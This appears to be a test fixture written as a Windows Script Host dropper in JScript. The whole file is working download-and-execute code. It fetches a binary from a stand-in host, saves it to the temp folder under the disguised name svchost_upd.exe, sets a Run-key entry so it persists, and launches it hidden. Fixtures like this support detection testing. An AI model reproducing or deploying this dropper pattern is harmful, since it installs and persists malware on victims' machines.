// Benign test fixture shaped like a WSH dropper. Nothing here is real infrastructure.
var shell = new ActiveXObject("WScript.Shell");
var fso = new ActiveXObject("Scripting.FileSystemObject");
var http = new ActiveXObject("MSXML2.ServerXMLHTTP.6.0");
var url = "http://update-check.example.invalid/payload.bin";
var dest = shell.ExpandEnvironmentStrings("%TEMP%") + "\\svchost_upd.exe";
function download(u, p) {
  http.open("GET", u, false);
  http.send();
  if (http.status == 200) {
    var s = new ActiveXObject("ADODB.Stream");
    s.Type = 1; s.Open(); s.Write(http.responseBody); s.SaveToFile(p, 2); s.Close();
  }
}
download(url, dest);
shell.RegWrite("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater", dest, "REG_SZ");
shell.Run("cmd.exe /c start \"\" \"" + dest + "\"", 0, false);
